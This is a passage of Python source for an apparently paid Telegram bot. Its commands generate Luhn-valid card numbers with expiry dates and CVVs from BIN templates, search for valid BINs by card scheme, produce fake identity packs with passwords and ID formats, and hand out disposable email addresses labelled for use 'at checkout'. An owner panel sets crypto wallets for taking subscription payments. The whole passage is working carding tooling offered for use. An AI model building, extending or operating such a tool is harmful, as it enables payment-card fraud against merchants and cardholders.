        if _is_luhn_valid(result):
            return result
    return result


def _generate_cards(bin_template: str, qty: int = 10) -> list[str]:
    parts = re.findall(r"[\dxX]+", bin_template or "")
    if not parts:
        return []
    cc_tpl = parts[0]
    if not cc_tpl or len(cc_tpl) < 6:
        return []
    mm_tpl = parts[1] if len(parts) > 1 else "rnd"
    yy_tpl = parts[2] if len(parts) > 2 else "rnd"
    cvv_tpl = parts[3] if len(parts) > 3 else "rnd"
    cur_year = datetime.now().year
    cards = []
    for _ in range(qty):
        cc = _generate_cc(cc_tpl)
        mm = (mm_tpl.zfill(2) if mm_tpl != "rnd" and mm_tpl.isdigit()
              else str(random.randint(1, 12)).zfill(2))
        yy = ((yy_tpl if len(yy_tpl) == 4 else f"20{yy_tpl}")
              if yy_tpl != "rnd" and yy_tpl.isdigit()
              else str(random.randint(cur_year, cur_year + 6)))
        cvv = (cvv_tpl if cvv_tpl != "rnd" and cvv_tpl.isdigit()
               else str(random.randint(1000, 9999) if cc[0] == "3"
                        else random.randint(100, 999)))
        cards.append(f"{cc}|{mm}|{yy}|{cvv}")
    return cards


def _gen_bin_info_text(info: dict) -> str:
    if not info:
        return ui_kv("BIN Info", "Unavailable", mono=False)
    scheme = html.escape(str(info.get("scheme") or info.get("brand") or "Unknown").upper())
    ctype = html.escape(str(info.get("type") or "Unknown"))
    bank = html.escape(str(info.get("bank") or "Unknown"))
    country = html.escape(_country_name(info.get("country", "Unknown")))
    flag = _country_flag_html(info)
    return "\n".join([
        ui_kv("Scheme", scheme, mono=False),
        ui_kv("Type", ctype, mono=False),
        ui_kv("Bank", bank, mono=False),
        ui_kv("Country", f"{country}{flag}", mono=False),
    ])


_gen_buttons = {
    "inline_keyboard": [
        [{
            "text": "𝗥𝗲-𝗚𝗲𝗻",
            "callback_data": "gen_regen",
            "style": "primary",
            "icon_custom_emoji_id": "5373346752671804066",
        }],
        [{
            "text": "𝗘𝘅𝗶𝘁",
            "callback_data": "gen_exit",
            "style": "danger",
            "icon_custom_emoji_id": "5447644880824181073",
        }],
    ]
}


def _gen_message(template: str, cards: list[str], info: dict) -> str:
    formatted = "\n".join(f"<code>{html.escape(c)}</code>" for c in cards)
    return (
        f"{ui_head('Cards Generated', E_OK)}\n\n"
        f"{ui_kv('BIN', template)}\n"
        f"{ui_kv('Cards', len(cards))}\n\n"
        f"{formatted}\n\n"
        f"{ui_section('BIN Info', E_GATE)}\n"
        f"{_gen_bin_info_text(info)}"
    )


def _extract_bin_template_from_message(text: str) -> str | None:
    for line in (text or "").splitlines():
        if "𝗕𝗜𝗡" not in line:
            continue
        tail = line.split("𝗕𝗜𝗡", 1)[1].strip()
        m = re.match(r"([0-9xX|rRnNdD]+)", tail)
        if m:
            return m.group(1)
    return None


async def gen_handler(message: types.Message):
    if not await _require_plan(message):
        return
    args = (message.text or "").split(maxsplit=1)
    if len(args) < 2:
        await message.reply(
            f"{ui_head('Card Generator', E_BOLT)}\n\n"
            f"{ui_cmd('/gen BIN', 'example: /gen 4000020000000000|rnd|rnd|rnd')}",
            parse_mode="HTML",
        )
        return
    template = args[1].strip()
    cards = _generate_cards(template)
    if not cards:
        await message.reply(
            f"{ui_head('Error', E_FAIL)}\n\n{ui_note('Invalid format')}",
            parse_mode="HTML",
        )
        return
    info = await lookup_bin_info(template)
    await message.reply(
        _gen_message(template, cards, info),
        parse_mode="HTML",
        reply_markup=_gen_buttons,
    )


async def gen_regen_callback(callback_query: types.CallbackQuery):
    if not await _callback_has_plan(callback_query):
        await callback_query.answer("Access denied", show_alert=True)
        return
    template = _extract_bin_template_from_message(callback_query.message.text or "")
    if not template:
        await callback_query.answer("BIN not found", show_alert=True)
        return
    cards = _generate_cards(template)
    info = await lookup_bin_info(template)
    await callback_query.message.edit_text(
        _gen_message(template, cards, info), parse_mode="HTML", reply_markup=_gen_buttons,
    )
    await callback_query.answer("Regenerated")


async def gen_exit_callback(callback_query: types.CallbackQuery):
    try:
        await callback_query.message.delete()
    except Exception:
        pass
    await callback_query.answer("Closed")


_SCHEME_ALIASES = {
    "visa": "visa", "mc": "mastercard", "mastercard": "mastercard",
    "amex": "amex", "americanexpress": "amex", "discover": "discover",
    "unionpay": "unionpay", "jcb": "jcb", "diners": "diners",
}
_MAX_GENX = 10


def _normalize_scheme(raw: str) -> str | None:
    return _SCHEME_ALIASES.get(re.sub(r"[^a-z]", "", (raw or "").lower()))


def _candidate_bin6_for_scheme(scheme: str) -> str:
    if scheme == "visa":
        return f"4{random.randint(0, 99999):05d}"
    if scheme == "mastercard":
        return f"{random.choice([51, 52, 53, 54, 55])}{random.randint(0, 9999):04d}"
    if scheme == "amex":
        return f"{random.choice([34, 37])}{random.randint(0, 9999):04d}"
    if scheme == "discover":
        return f"6011{random.randint(0, 99):02d}"
    if scheme == "unionpay":
        return f"{random.choice([62, 81])}{random.randint(0, 9999):04d}"
    if scheme == "jcb":
        return f"35{random.randint(0, 9999):04d}"
    if scheme == "diners":
        return f"36{random.randint(0, 9999):04d}"
    return f"{random.randint(0, 999999):06d}"


def _scheme_matches(info: dict, scheme: str) -> bool:
    txt = f"{info.get('scheme', '')} {info.get('brand', '')}".upper()
    if scheme == "mastercard":
        return "MASTERCARD" in txt
    if scheme == "amex":
        return "AMEX" in txt or "AMERICAN EXPRESS" in txt
    if scheme == "visa":
        return "VISA" in txt
    if scheme == "discover":
        return "DISCOVER" in txt
    if scheme == "unionpay":
        return "UNION" in txt
    if scheme == "jcb":
        return "JCB" in txt
    if scheme == "diners":
        return "DINER" in txt
    return False


async def _generate_bins_by_scheme(scheme: str, qty: int) -> list[dict]:
    out: list[dict] = []
    seen: set[str] = set()
    max_attempts = qty * 20
    attempts = 0
    sem = asyncio.Semaphore(5)

    async def _lookup(b6: str):
        async with sem:
            return await lookup_bin_info(b6)

    while len(out) < qty and attempts < max_attempts:
        candidates = []
        while len(candidates) < 10 and attempts < max_attempts:
            attempts += 1
            b6 = _candidate_bin6_for_scheme(scheme)
            if b6 in seen:
                continue
            seen.add(b6)
            candidates.append(b6)
        if not candidates:
            break
        looked = await asyncio.gather(*(_lookup(b) for b in candidates), return_exceptions=True)
        for info in looked:
            if not isinstance(info, dict) or not info:
                continue
            if _scheme_matches(info, scheme):
                out.append(info)
                if len(out) >= qty:
                    break
    return out


def _genx_message(scheme: str, qty: int, bins: list[dict]) -> str:
    lines = []
    for b in bins:
        b6 = html.escape(str(b.get("bin") or b.get("bin6") or "Unknown"))
        btype = html.escape(str(b.get("type") or "Unknown"))
        bank = html.escape(str(b.get("bank") or "Unknown"))
        country = html.escape(_country_name(b.get("country", "Unknown")))
        flag = _country_flag_html(b)
        lines.append(
            f"<code>{b6}</code> · {btype} · {bank} · {country}{flag}"
        )
    return (
        f"{ui_head('GenX Random BINs', E_OK)}\n\n"
        f"{ui_kv('Meta GX', f'{scheme}|{qty}')}\n"
        f"{ui_kv('Scheme', scheme.upper())}\n"
        f"{ui_kv('Requested', qty)}\n"
        f"{ui_kv('Found', len(bins))}\n\n"
        f"{ui_section('Results', E_GATE)}\n"
        + "\n".join(lines)
    )


def _parse_genx_meta(text: str) -> tuple[str, int] | None:
    for line in (text or "").splitlines():
        if "𝗠𝗲𝘁𝗮 𝗚𝗫" not in line:
            continue
        m = re.search(r"([a-z]+)\|(\d+)", line)
        if m:
            return m.group(1), int(m.group(2))
    return None


_genx_buttons = {
    "inline_keyboard": [
        [{
            "text": "𝗥𝗲-𝗚𝗲𝗻",
            "callback_data": "genx_regen",
            "style": "primary",
            "icon_custom_emoji_id": "5373346752671804066",
        }],
        [{
            "text": "𝗘𝘅𝗶𝘁",
            "callback_data": "genx_exit",
            "style": "danger",
            "icon_custom_emoji_id": "5447644880824181073",
        }],
    ]
}


async def genx_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = (message.text or "").split()
    if len(tokens) < 2:
        await message.reply(
            f"{ui_head('GenX', E_BOLT)}\n\n"
            f"{ui_cmd('/genx [scheme] [qty]', 'schemes: visa mc mastercard amex discover unionpay jcb diners')}",
            parse_mode="HTML",
        )
        return
    scheme = _normalize_scheme(tokens[1])
    if not scheme:
        await message.reply(
            f"{ui_head('GenX', E_FAIL)}\n\n{ui_note('Invalid scheme')}",
            parse_mode="HTML",
        )
        return
    qty = 10
    if len(tokens) >= 3:
        if not tokens[2].isdigit():
            await message.reply(
                f"{ui_head('GenX', E_FAIL)}\n\n{ui_note(f'Qty must be 1-{_MAX_GENX}')}",
                parse_mode="HTML",
            )
            return
        qty = int(tokens[2])
    if qty < 1 or qty > _MAX_GENX:
        await message.reply(
            f"{ui_head('GenX', E_FAIL)}\n\n{ui_note(f'Qty must be 1-{_MAX_GENX}')}",
            parse_mode="HTML",
        )
        return
    bins = await _generate_bins_by_scheme(scheme, qty)
    if not bins:
        await message.reply(
            f"{ui_head('GenX', E_FAIL)}\n\n{ui_note('No matching BINs found')}",
            parse_mode="HTML",
        )
        return
    await message.reply(
        _genx_message(scheme, qty, bins),
        parse_mode="HTML",
        reply_markup=_genx_buttons,
    )


async def genx_regen_callback(callback_query: types.CallbackQuery):
    if not await _callback_has_plan(callback_query):
        await callback_query.answer("Access denied", show_alert=True)
        return
    meta = _parse_genx_meta(callback_query.message.text or "")
    if not meta:
        await callback_query.answer("Meta not found", show_alert=True)
        return
    scheme, qty = meta
    if qty < 1 or qty > _MAX_GENX:
        await callback_query.answer("Invalid qty", show_alert=True)
        return
    bins = await _generate_bins_by_scheme(scheme, qty)
    if not bins:
        await callback_query.answer("Regen failed", show_alert=True)
        return
    await callback_query.message.edit_text(
        _genx_message(scheme, qty, bins), parse_mode="HTML", reply_markup=_genx_buttons,
    )
    await callback_query.answer("Regenerated")


async def genx_exit_callback(callback_query: types.CallbackQuery):
    try:
        await callback_query.message.delete()
    except Exception:
        pass
    await callback_query.answer("Closed")


# ── Random identities (/rand, /randplus) ─────────────────────────────────────

async def _callback_has_plan(callback_query: types.CallbackQuery) -> bool:
    if not callback_query.from_user:
        return False
    uid = callback_query.from_user.id
    if await asyncio.to_thread(_free_mode):
        return True
    if await _is_staff(uid):
        return True
    pdata = await asyncio.to_thread(get_premium, uid)
    return bool(pdata and float(pdata.get("expiry") or 0) > time.time())


def _identity_country_value(country_label: str, nat_code: str) -> str:
    flag = _iso_to_flag(nat_code)
    esc = html.escape(country_label or "Unknown")
    if flag:
        cid = COUNTRY_FLAG_EMOJI_IDS.get(flag)
        suffix = (f' <tg-emoji emoji-id="{cid}">{flag}</tg-emoji>' if cid else f" {flag}")
    else:
        suffix = ""
    return f"<code>{esc}</code>{suffix}"


def _identity_full_name(data: dict) -> str:
    parts = []
    t = str(data.get("title") or "").strip()
    if t:
        parts.append(html.escape(t))
    parts.append(html.escape(str(data.get("first") or "")))
    parts.append(html.escape(str(data.get("last") or "")))
    return " ".join(p for p in parts if p).strip() or "—"


def _rand_markup(shown: str) -> dict:
    return {"inline_keyboard": [
        [{
            "text": "𝗥𝗲-𝗚𝗲𝗻",
            "callback_data": f"rand_regen:{shown}",
            "style": "primary",
            "icon_custom_emoji_id": "5373346752671804066",
        }],
        [{
            "text": "𝗘𝘅𝗶𝘁",
            "callback_data": "rand_exit",
            "style": "danger",
            "icon_custom_emoji_id": "5447644880824181073",
        }],
    ]}


def _randplus_markup(shown: str) -> dict:
    return {"inline_keyboard": [
        [{
            "text": "𝗥𝗲-𝗚𝗲𝗻",
            "callback_data": f"randplus_regen:{shown}",
            "style": "primary",
            "icon_custom_emoji_id": "5373346752671804066",
        }],
        [{
            "text": "𝗘𝘅𝗶𝘁",
            "callback_data": "randplus_exit",
            "style": "danger",
            "icon_custom_emoji_id": "5447644880824181073",
        }],
    ]}


def _rand_message_html(shown_country: str, data: dict) -> str:
    shown = shown_country.strip().upper()
    nat = str(data.get("nat") or normalize_country_code(shown) or "").upper()
    country_label = str(data.get("country") or "")
    note = str(data.get("fallback_reason") or "").strip()
    lines = [
        ui_kv("Request", shown),
        ui_kv("Name", _identity_full_name(data), mono=False),
    ]
    if (data.get("gender") or "").strip():
        lines.append(ui_kv("Gender", str(data.get("gender")), mono=False))
    lines.append(ui_kv("Email", str(data.get("email") or "—")))
    phone = str(data.get("phone") or "").strip()
    cell = str(data.get("cell") or "").strip()
    if phone:
        lines.append(ui_kv("Phone", phone))
    if cell and cell != phone:
        lines.append(ui_kv("Cell", cell))
    lines += [
        ui_kv("Street", str(data.get("street") or "—")),
        ui_kv("City", str(data.get("city") or "—")),
    ]
    if (data.get("state") or "").strip():
        lines.append(ui_kv("State", str(data.get("state")), mono=False))
    lines.append(ui_kv("Postcode", str(data.get("postcode") or "—")))
    lines.append(ui_kv("Country", _identity_country_value(country_label, nat), mono=False))
    if (data.get("dob") or "").strip():
        lines.append(ui_kv("DOB", str(data.get("dob"))))
    id_name = str(data.get("id_name") or "").strip()
    id_value = str(data.get("id_value") or "").strip()
    if id_name or id_value:
        lines.append(ui_kv("ID", (id_name + ": " + id_value).strip(": "), mono=False))
    if note:
        lines.append(ui_note(note))
    return (
        f"{ui_head('Random Identity', E_OK)}\n\n"
        + "\n".join(lines)
    )


def _randplus_message_html(shown_country: str, data: dict) -> str:
    shown = shown_country.strip().upper()
    nat = str(data.get("nat") or normalize_country_code(shown) or "").upper()
    country_label = str(data.get("country") or "")
    note = str(data.get("fallback_reason") or "").strip()
    lines = [
        ui_kv("Request", shown),
        ui_kv("Name", _identity_full_name(data), mono=False),
    ]
    if (data.get("gender") or "").strip():
        lines.append(ui_kv("Gender", str(data.get("gender")), mono=False))
    lines += [
        ui_kv("Username", str(data.get("username") or "—")),
        ui_kv("Password", str(data.get("password") or "—")),
        ui_kv("Email", str(data.get("email") or "—")),
    ]
    phone = str(data.get("phone") or "").strip()
    cell = str(data.get("cell") or "").strip()
    if phone:
        lines.append(ui_kv("Phone", phone))
    if cell and cell != phone:
        lines.append(ui_kv("Cell", cell))
    lines += [
        ui_kv("Company", str(data.get("company") or "—"), mono=False),
        ui_kv("Job", str(data.get("job_title") or "—"), mono=False),
        ui_kv("Website", str(data.get("website") or "—")),
        ui_kv("Street", str(data.get("street") or "—")),
        ui_kv("City", str(data.get("city") or "—")),
    ]
    if (data.get("state") or "").strip():
        lines.append(ui_kv("State", str(data.get("state")), mono=False))
    lines.append(ui_kv("Postcode", str(data.get("postcode") or "—")))
    lines.append(ui_kv("Country", _identity_country_value(country_label, nat), mono=False))
    if (data.get("dob") or "").strip():
        lines.append(ui_kv("DOB", str(data.get("dob"))))
    if (data.get("registered_since") or "").strip():
        lines.append(ui_kv("Registered", str(data.get("registered_since"))))
    lines.append(ui_kv("ID Format", str(data.get("ssn_style") or "—"), mono=False))
    lines.append(ui_kv("Driver Lic", str(data.get("drivers_style") or "—"), mono=False))
    id_name = str(data.get("id_name") or "").strip()
    id_value = str(data.get("id_value") or "").strip()
    if id_name or id_value:
        lines.append(ui_kv("National ID", (id_name + ": " + id_value).strip(": "), mono=False))
    if note:
        lines.append(ui_note(note))
    return (
        f"{ui_head('Rand+ Full Pack', E_OK)}\n\n"
        + "\n".join(lines)
    )


def _rand_codes_help() -> str:
    lines = []
    for iso2, name in sorted(RANDOMUSER_COUNTRY_NAMES.items()):
        flag = _iso_to_flag(iso2)
        cid = COUNTRY_FLAG_EMOJI_IDS.get(flag) if flag else None
        suffix = (f' <tg-emoji emoji-id="{cid}">{flag}</tg-emoji>' if cid else (f" {flag}" if flag else ""))
        lines.append(f"<code>{iso2}</code>{TAB}{html.escape(name)}{suffix}")
    return f"{ui_head('Rand Country Codes', E_OK)}\n\n" + "\n".join(lines)


async def rand_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = (message.text or "").split()
    if len(tokens) < 2:
        await message.reply(
            f"{ui_head('Rand', E_BOLT)}\n\n"
            f"{ui_cmd('/rand [country code]', 'example: /rand US')}\n"
            f"{ui_cmd('/rand code', 'list supported codes')}",
            parse_mode="HTML",
        )
        return
    code = tokens[1]
    if code.strip().lower() in ("code", "codes"):
        await message.reply(_rand_codes_help(), parse_mode="HTML")
        return
    shown = code.strip().upper()
    if normalize_country_code(code) is None:
        await message.reply(
            f"{ui_head('Rand', E_FAIL)}\n\n{ui_note('Use a valid 2-letter country code (e.g. US, FR)')}",
            parse_mode="HTML",
        )
        return
    data = await generate_random_identity(code)
    if not data:
        await message.reply(
            f"{ui_head('Rand', E_FAIL)}\n\n{ui_note('Could not generate details')}",
            parse_mode="HTML",
        )
        return
    await message.reply(
        _rand_message_html(shown, data), parse_mode="HTML", reply_markup=_rand_markup(shown),
    )


async def rand_regen_callback(callback_query: types.CallbackQuery):
    if not await _callback_has_plan(callback_query):
        await callback_query.answer("Access denied", show_alert=True)
        return
    data_cb = callback_query.data or ""
    shown = data_cb.split(":", 1)[1].strip().upper() if ":" in data_cb else ""
    if normalize_country_code(shown) is None:
        await callback_query.answer("Invalid country", show_alert=True)
        return
    data = await generate_random_identity(shown)
    if not data:
        await callback_query.answer("Generation failed", show_alert=True)
        return
    await callback_query.message.edit_text(
        _rand_message_html(shown, data), parse_mode="HTML", reply_markup=_rand_markup(shown),
    )
    await callback_query.answer("Regenerated")


async def rand_exit_callback(callback_query: types.CallbackQuery):
    try:
        await callback_query.message.delete()
    except Exception:
        pass
    await callback_query.answer("Closed")


async def randplus_handler(message: types.Message):
    if not await _require_plan(message):
        return
    tokens = (message.text or "").split()
    if len(tokens) < 2:
        await message.reply(
            f"{ui_head('Rand+', E_BOLT)}\n\n"
            f"{ui_cmd('/randplus [country code]', 'full identity pack')}",
            parse_mode="HTML",
        )
        return
    code = tokens[1]
    shown = code.strip().upper()
    if normalize_country_code(code) is None:
        await message.reply(
            f"{ui_head('Rand+', E_FAIL)}\n\n{ui_note('Use a valid 2-letter country code')}",
            parse_mode="HTML",
        )
        return
    data = await generate_random_identity_plus(code)
    if not data:
        await message.reply(
            f"{ui_head('Rand+', E_FAIL)}\n\n{ui_note('Could not generate')}",
            parse_mode="HTML",
        )
        return
    await message.reply(
        _randplus_message_html(shown, data), parse_mode="HTML", reply_markup=_randplus_markup(shown),
    )


async def randplus_regen_callback(callback_query: types.CallbackQuery):
    if not await _callback_has_plan(callback_query):
        await callback_query.answer("Access denied", show_alert=True)
        return
    data_cb = callback_query.data or ""
    shown = data_cb.split(":", 1)[1].strip().upper() if ":" in data_cb else ""
    if normalize_country_code(shown) is None:
        await callback_query.answer("Invalid country", show_alert=True)
        return
    data = await generate_random_identity_plus(shown)
    if not data:
        await callback_query.answer("Failed", show_alert=True)
        return
    await callback_query.message.edit_text(
        _randplus_message_html(shown, data), parse_mode="HTML",
        reply_markup=_randplus_markup(shown),
    )
    await callback_query.answer("Regenerated")


async def randplus_exit_callback(callback_query: types.CallbackQuery):
    try:
        await callback_query.message.delete()
    except Exception:
        pass
    await callback_query.answer("Closed")


# ── Fake mail (/fakemail) ────────────────────────────────────────────────────

_FAKEMAIL_SESSIONS: dict[int, dict] = {}
_FAKEMAIL_SEEN: dict[int, set[int]] = {}


def _fakemail_markup() -> dict:
    return {"inline_keyboard": [
        [
            {
                "text": "𝗥𝗲𝗳𝗿𝗲𝘀𝗵",
                "callback_data": "fakemail:refresh",
                "style": "primary",
                "icon_custom_emoji_id": "5260726538302660868",
            },
            {
                "text": "𝗡𝗲𝘄 𝗺𝗮𝗶𝗹",
                "callback_data": "fakemail:new",
                "style": "primary",
                "icon_custom_emoji_id": "5445347129155419150",
            },
        ],
        [{
            "text": "𝗘𝘅𝗶𝘁",
            "callback_data": "fakemail:exit",
            "style": "danger",
            "icon_custom_emoji_id": "5447644880824181073",
        }],
    ]}


def _fakemail_inbox_html(email: str, msgs: list[dict], created_now: bool) -> str:
    lines = [
        ui_head("Fake Mail", E_STAR),
        "",
        ui_kv("Email", email),
        "",
        ui_note("New address created. Use it at checkout." if created_now
                else "Active mailbox. Refresh to check new mail."),
        "",
        ui_section("Inbox", E_TOOLS),
        "",
    ]
    if not msgs:
        lines.append(ui_note("No emails yet."))
    else:
        for m in msgs:
            uid_val = html.escape(str(m.get("uid") or "—"))
            date = html.escape(str(m.get("date") or "—"))
            frm = html.escape(str(m.get("from_email") or "—"))
            subj = html.escape(str(m.get("subject") or "—"))
            lines.append(
                f'<b>#{uid_val}</b>  <code>{frm}</code>  {date}\n{subj}\n'
            )
    return "\n".join(lines).rstrip()


def _fakemail_message_html(email: str, msg: dict) -> str:
    body_html = str(msg.get("body_html") or "").strip()
    body_text = str(msg.get("body") or "").strip()
    if body_html:
        body = body_html
    else:
        body = html.escape(body_text or "—").replace("\n", "<br>")
    return (
        f"{ui_head('Fake Mail Message', E_STAR)}\n\n"
        f"{ui_kv('To', email)}\n"
        f"{ui_kv('UID', msg.get('uid') or '—')}\n"
        f"{ui_kv('From', msg.get('from_email') or '—')}\n"
        f"{ui_kv('Date', msg.get('date') or '—')}\n"
        f"{ui_kv('Subject', msg.get('subject') or '—')}\n\n"
        f"{body}"
    )


async def _fakemail_send_new(user_id: int, session: dict, msgs: list[dict], base_message, suppress_send: bool):
    seen = _FAKEMAIL_SEEN.setdefault(user_id, set())
    new_msgs = []
    for m in msgs:
        mid = int(m.get("uid") or 0)
        if mid <= 0 or mid in seen:
            continue
        seen.add(mid)
        new_msgs.append(m)
    if suppress_send or not new_msgs:
        return
    email = str(session.get("email") or "")
    for m in new_msgs:
        mid = int(m.get("uid") or 0)
        full = await _fakemail.fetch_message(session, mid) if mid > 0 else None
        src = full if isinstance(full, dict) else m
        path = ""
        try:
            fd, path = tempfile.mkstemp(suffix=".html", prefix="fakemail_")
            with os.fdopen(fd, "w", encoding="utf-8") as f:
                f.write(_fakemail.build_message_page(email, src))
            caption = (
                f"{ui_head('Fake Mail', E_STAR)}\n\n"
                f"{ui_kv('Subject', str(src.get('subject') or 'No subject'), mono=False)}"
            )
            with open(path, "rb") as doc:
                await base_message.bot.send_document(
                    base_message.chat.id, doc, caption=caption, parse_mode="HTML",
                )
        except Exception:
            logger.debug("fakemail new-message send failed", exc_info=True)
        finally:
            if path:
                try:
                    os.remove(path)
                except Exception:
                    pass


async def fakemail_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not message.from_user:
        return
    user_id = message.from_user.id
    parts = (message.text or "").split(maxsplit=1)
    session = _FAKEMAIL_SESSIONS.get(user_id)
    if len(parts) == 2:
        if not session:
            await message.reply(
                f"{ui_head('Fake Mail', E_FAIL)}\n\n{ui_note('No active mailbox. Use /fakemail first')}",
                parse_mode="HTML",
            )
            return
        try:
            mid = int(parts[1].strip())
        except ValueError:
            await message.reply(
                f"{ui_head('Fake Mail', E_FAIL)}\n\n{ui_note('Invalid UID')}",
                parse_mode="HTML",
            )
            return
        msg = await _fakemail.fetch_message(session, mid)
        if not msg:
            await message.reply(
                f"{ui_head('Fake Mail', E_FAIL)}\n\n{ui_note('Could not load that message')}",
                parse_mode="HTML",
            )
            return
        await message.reply(
            _fakemail_message_html(str(session.get("email") or ""), msg),
            parse_mode="HTML",
        )
        return

    created_now = False
    if not session:
        session = await _fakemail.generate_mailbox()
        if not session:
            rem = _fakemail.gen_rate_limit_remaining()
            msg = (f"Provider rate-limit hit. Try again in {rem}s." if rem > 0
                   else "Could not generate mail address. Try again.")
            await message.reply(
                f"{ui_head('Fake Mail', E_WARN)}\n\n{ui_note(msg)}",
                parse_mode="HTML",
            )
            return
        _FAKEMAIL_SESSIONS[user_id] = session
        _FAKEMAIL_SEEN[user_id] = set()
        created_now = True

    msgs = await _fakemail.fetch_messages(session)
    inbox_msg = await message.reply(
        _fakemail_inbox_html(str(session.get("email") or ""), msgs, created_now),
        parse_mode="HTML",
        reply_markup=_fakemail_markup(),
    )
    await _fakemail_send_new(user_id, session, msgs, inbox_msg, suppress_send=created_now)


async def fakemail_refresh_callback(callback_query: types.CallbackQuery):
    if not await _callback_has_plan(callback_query):
        await callback_query.answer("Access denied", show_alert=True)
        return
    user_id = callback_query.from_user.id
    session = _FAKEMAIL_SESSIONS.get(user_id)
    created_now = False
    if not session:
        session = await _fakemail.generate_mailbox()
        if not session:
            rem = _fakemail.gen_rate_limit_remaining()
            await callback_query.answer(
                f"Rate-limit. Try in {rem}s" if rem > 0 else "Failed to get email",
                show_alert=True,
            )
            return
        _FAKEMAIL_SESSIONS[user_id] = session
        _FAKEMAIL_SEEN[user_id] = set()
        created_now = True
    msgs = await _fakemail.fetch_messages(session)
    try:
        await callback_query.message.edit_text(
            _fakemail_inbox_html(str(session.get("email") or ""), msgs, created_now),
            parse_mode="HTML",
            reply_markup=_fakemail_markup(),
        )
    except Exception:
        pass
    await callback_query.answer("Refreshed")
    await _fakemail_send_new(user_id, session, msgs, callback_query.message, suppress_send=False)


async def fakemail_new_callback(callback_query: types.CallbackQuery):
    if not await _callback_has_plan(callback_query):
        await callback_query.answer("Access denied", show_alert=True)
        return
    user_id = callback_query.from_user.id
    session = await _fakemail.generate_mailbox()
    if not session:
        rem = _fakemail.gen_rate_limit_remaining()
        await callback_query.answer(
            f"New mail rate-limited. {rem}s" if rem > 0 else "Failed to generate email",
            show_alert=True,
        )
        return
    _FAKEMAIL_SESSIONS[user_id] = session
    _FAKEMAIL_SEEN[user_id] = set()
    msgs = await _fakemail.fetch_messages(session)
    try:
        await callback_query.message.edit_text(
            _fakemail_inbox_html(str(session.get("email") or ""), msgs, True),
            parse_mode="HTML",
            reply_markup=_fakemail_markup(),
        )
    except Exception:
        pass
    await callback_query.answer("New mail set")
    await _fakemail_send_new(user_id, session, msgs, callback_query.message, suppress_send=True)


async def fakemail_exit_callback(callback_query: types.CallbackQuery):
    try:
        await callback_query.message.delete()
    except Exception:
        pass
    await callback_query.answer("Closed")


# ── Payment methods / wallet owner panel ─────────────────────────────────────

_PAYMENT_METHODS = [
    ("usdt_trc20", "𝗨𝗦𝗗𝗧 𝗧𝗥𝗖20"),
    ("usdt_bep20", "𝗨𝗦𝗗𝗧 𝗕𝗘𝗣20"),
    ("btc", "𝗕𝗧𝗖"),
    ("ltc", "𝗟𝗧𝗖"),
]


def _payment_method_enabled(settings: dict, key: str) -> bool:
    pm = settings.get("payment_methods")
    if isinstance(pm, dict) and key in pm:
        return bool(pm.get(key))
    return bool((settings.get("wallets") or {}).get(key))


def _enabled_wallet_display(settings: dict) -> str:
    wallets = settings.get("wallets") or {}
    lines = []
    for key, label in _PAYMENT_METHODS:
        addr = str(wallets.get(key) or "").strip()
        if addr and _payment_method_enabled(settings, key):
            lines.append(f"<b>{label}</b>\n<code>{html.escape(addr)}</code>")
    return "\n\n".join(lines) if lines else "No wallets set — contact owner"


def _payment_panel_text(settings: dict) -> str:
    wallets = settings.get("wallets") or {}
    lines = []
    for key, label in _PAYMENT_METHODS:
        enabled = _payment_method_enabled(settings, key)
        addr = str(wallets.get(key) or "").strip()
        state = f"{E_OK} ON" if enabled else f"{E_FAIL} OFF"
        lines.append(
            f"{ui_kv(label, state, mono=False)}\n"
            f"{ui_kv('Address', addr or 'not set')}"
        )
    return (
        f"{ui_head('Payment Methods', E_STAR)}\n\n"
        + "\n\n".join(lines)
        + f"\n\n{ui_note('Tap a method to toggle or set its wallet address')}"
    )


def _payment_panel_markup(settings: dict) -> dict:
    rows = []
    for key, label in _PAYMENT_METHODS:
        enabled = _payment_method_enabled(settings, key)
        rows.append([
            {
                "text": f"{label} {'ON' if enabled else 'OFF'}",
                "callback_data": f"paypanel:toggle:{key}",
                "style": "success" if enabled else "danger",
                "icon_custom_emoji_id": ("5260726538302660868" if enabled
                                          else "5260342697075416641"),
            },
            {
                "text": "𝗦𝗲𝘁 𝗪𝗮𝗹𝗹𝗲𝘁",
                "callback_data": f"paypanel:set:{key}",
                "style": "primary",
                "icon_custom_emoji_id": "5447611706496808621",
            },
        ])
    rows.append([{
        "text": "𝗕𝗮𝗰𝗸",
        "callback_data": "owner_panel",
        "style": "success",
        "icon_custom_emoji_id": "5445408306669582934",
    }])
    return {"inline_keyboard": rows}


async def paymethods_handler(message: types.Message):
    if not _is_owner(message.from_user.id):
        return
    settings = await asyncio.to_thread(get_settings)
    await message.reply(
        _payment_panel_text(settings), parse_mode="HTML",
        reply_markup=_payment_panel_markup(settings),
    )


async def callback_paypanel(call: types.CallbackQuery, state: FSMContext):
    if not _is_owner(call.from_user.id):
        await call.answer("Not authorized", show_alert=True)
        return
    data = call.data or ""
    parts = data.split(":")
    if len(parts) < 2 or parts[1] == "main":
        settings = await asyncio.to_thread(get_settings)
        await call.message.edit_text(
            _payment_panel_text(settings), parse_mode="HTML",
            reply_markup=_payment_panel_markup(settings),
        )
        await call.answer()
        return
    action = parts[1]
    key = parts[2] if len(parts) > 2 else ""
    valid_keys = {k for k, _ in _PAYMENT_METHODS}
    if key not in valid_keys:
        await call.answer("Unknown method", show_alert=True)
        return
    if action == "toggle":
        settings = await asyncio.to_thread(get_settings)
        current = _payment_method_enabled(settings, key)
        pm = dict(settings.get("payment_methods") or {})
        pm[key] = not current
        await asyncio.to_thread(set_setting, "payment_methods", pm)
        settings = await asyncio.to_thread(get_settings)
        await call.message.edit_text(
            _payment_panel_text(settings), parse_mode="HTML",
            reply_markup=_payment_panel_markup(settings),
        )
        await call.answer("Updated")
        return
    if action == "set":
        await state.set_state(PaymentStates.waiting_address)
        await state.update_data(pay_key=key)
        label = dict(_PAYMENT_METHODS).get(key, key)
        await call.message.edit_text(
            f"{ui_head('Set Wallet', E_BOLT)}\n\n"
            f"{ui_kv('Method', label, mono=False)}\n\n"
            f"{ui_note('Send the wallet address or /cancel')}",
            parse_mode="HTML",
        )
        await call.answer()
        return
    await call.answer()


async def payment_address_handler(message: types.Message, state: FSMContext):
    if not _is_owner(message.from_user.id):
        await state.finish()
        return
    text = (message.text or "").strip()
    if text.startswith("/"):
        await state.finish()
        await message.reply(
